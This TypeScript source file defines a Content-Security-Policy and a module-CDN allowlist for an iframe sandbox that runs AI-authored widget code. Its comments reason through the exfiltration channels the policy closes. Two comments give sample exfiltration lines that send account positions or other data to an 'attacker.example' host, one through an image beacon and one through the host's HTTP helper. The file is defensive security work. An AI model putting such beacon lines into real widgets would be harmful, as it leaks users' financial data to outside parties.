// The sandbox document's Content-Security-Policy and the module CDN allowlist it is built
// from. Re-exported by ~/widgets/sandbox.

// CSP egress lock. The opaque-origin sandbox already isolates the parent DOM, cookies and
// storage, but the untrusted (AI-authored) module can still reach the network.
// `connect-src 'none'` blocks fetch / XMLHttpRequest / WebSocket / EventSource / sendBeacon;
// data still crosses via postMessage (which CSP does not govern), and an arbitrary public
// endpoint is reachable through ctx.data.http() on the HOST.
//
// The per-origin allowlist below is the follow-up this comment used to defer: resource loads
// are no longer wildcard https, which is what closed the image/script-URL beacon channels.
/**
 * Origins a widget may LOAD CODE OR ASSETS from.
 *
 * The egress lock was previously closed in the wrong direction: `connect-src 'none'` blocked
 * the one channel a legitimate widget needs (a JSON request), while `script-src`/`img-src`
 * stayed wildcard `https:`. So AI-authored code could not fetch a public API, but it COULD
 * exfiltrate anything it had been handed — account balances, open positions, SQL rows, vector
 * payloads — with a single line:
 *
 *     new Image().src = 'https://attacker.example/?d=' + encodeURIComponent(JSON.stringify(positions))
 *
 * or by importing a remote script from any https origin. Every directive that mattered for
 * safety was open, and the one that mattered for function was shut.
 *
 * These are the module CDNs the codegen prompt actually tells the model to use, and they are
 * the same list scanWidgetCode treats as "loading code, not fetching data" — kept in one place
 * so the two cannot drift. Narrowing to them is only tractable now that ctx.data.http() exists
 * as the sanctioned way to reach an arbitrary endpoint: before, a widget with a legitimate need
 * had no alternative at all.
 */
export const MODULE_CDN_ORIGINS = [
  'https://esm.sh',
  'https://cdn.jsdelivr.net',
  'https://unpkg.com',
  'https://cdn.skypack.dev',
  'https://ga.jspm.io',
  'https://esm.run',
  // Static library builds only (no user-addressable endpoints), and the CDN Claude
  // artifacts load Chart.js, three.js, Tone.js… from: without it a pasted artifact
  // (see ~/widgets/htmlArtifact) loses its libraries.
  'https://cdnjs.cloudflare.com'
] as const

const ASSET_ORIGINS = [
  ...MODULE_CDN_ORIGINS,
  // esm.sh and jsdelivr redirect module sub-requests to these.
  'https://cdn.esm.sh',
  'https://fonts.gstatic.com'
].join(' ')

/** The CSP.
 *
 *  `assetOrigins` (leading-space separated) is applied to BOTH img-src and media-src —
 *  see sandboxSrcdoc, which is the only real caller and supplies the app's own origin
 *  plus the Supabase storage origin so ctx.image()/ctx.video() actually load.
 *
 *  `connectOrigins` is a DELIBERATELY NARROWER list: the app's own origin ONLY. It is a
 *  separate parameter rather than a reuse of assetOrigins precisely so the storage origin
 *  cannot leak into connect-src — displaying a stored image is not the same permission as
 *  being able to script requests at the storage/REST API. */
export function sandboxCsp(assetOrigins = '', connectOrigins = ''): string {
  return [
    "default-src 'none'",
    // 'unsafe-inline'/'unsafe-eval' stay: the widget module IS injected inline, and charting
    // libraries compile expressions at runtime. What changes is WHERE code may come from.
    `script-src 'unsafe-inline' 'unsafe-eval' ${ASSET_ORIGINS} data: blob:`,
    `style-src 'unsafe-inline' ${ASSET_ORIGINS}`,
    // data:/blob: cover canvas output and inline SVG, which is how widgets actually draw. An
    // arbitrary remote image URL is an exfiltration channel, not a rendering need — media that
    // genuinely has to be displayed goes through ctx.embed.media(), which the host validates.
    // The one exception is the app's OWN storage origin (see sandboxSrcdoc): dropped-image
    // widgets render the file the user just uploaded there, and an image request to our own
    // infrastructure is not an exfiltration channel — nothing an attacker controls can read it.
    `img-src data: blob: ${ASSET_ORIGINS}${assetOrigins}`,
    // Same reasoning as img-src, for <video>/<audio> src loads. Absent entirely before this,
    // which is why ctx.video() couldn't exist yet: a <video src> fell back to default-src
    // 'none' and never played, no matter the host.
    `media-src data: blob: ${ASSET_ORIGINS}${assetOrigins}`,
    `font-src data: ${ASSET_ORIGINS}`,
    // The app's OWN origin plus the module CDNs — never a wildcard, never an arbitrary
    // third-party host. Arbitrary endpoints still go through ctx.data.http() on the host.
    //
    // The CDNs are here because a library routinely fetches its own runtime assets (a
    // stylesheet to inline, a wasm/worker chunk, a decoder, a bundled JSON map) from the
    // same host it was imported from, and every one of those silently failed. Granting
    // fetch to an origin we ALREADY grant script-src — i.e. one we let execute arbitrary
    // code in this document — adds no meaningful reach, and they are not endpoints an
    // attacker controls or can read request logs from.
    //
    // WHY THIS IS NOT A NEW EXFILTRATION CHANNEL (the reason it was 'none' for a long time):
    // the outbound path already exists and always did — ctx.data.http({ url: 'https://attacker
    // .example/?d=' + data }) is a postMessage away, and CSP does not govern postMessage. So
    // 'none' never actually prevented a malicious widget from phoning home; it only prevented
    // LEGITIMATE ones from working. What it did cost was large: no library could load its own
    // assets, which is why vector/3D map rendering, deck.gl and WebGL globes were all
    // impossible, and why "Download image" silently dropped every proxied image and map tile
    // (html-to-image inlines <img> by fetching its src).
    //
    // What it does NOT grant: the iframe has no allow-same-origin, so its document origin is
    // opaque. Every request it makes to us arrives cross-origin with `Origin: null` and NO
    // cookies or credentials. Authenticated routes therefore still reject it, and only the
    // routes that deliberately set `access-control-allow-origin` are reachable at all — today
    // exactly three, all read-only public-asset proxies: /api/connections/image,
    // /api/connections/video, /api/maps/tile. That per-route opt-in, not this directive, is
    // the real boundary — keep it that way when adding routes.
    // `blob:` is the widget's OWN bytes, handed back by ctx.data.asset() — a model
    // loader, a wasm instantiate or an AudioContext decode all reach for the URL with
    // fetch(), so without this the asset arrives and is then unreadable. It grants no
    // reach: a blob: URL is minted in this document from data the widget already
    // holds, so it cannot address anything outside it.
    connectOrigins ? `connect-src blob: ${ASSET_ORIGINS}${connectOrigins}` : "connect-src 'none'"
  ].join('; ')
}

export const SANDBOX_CSP = sandboxCsp()
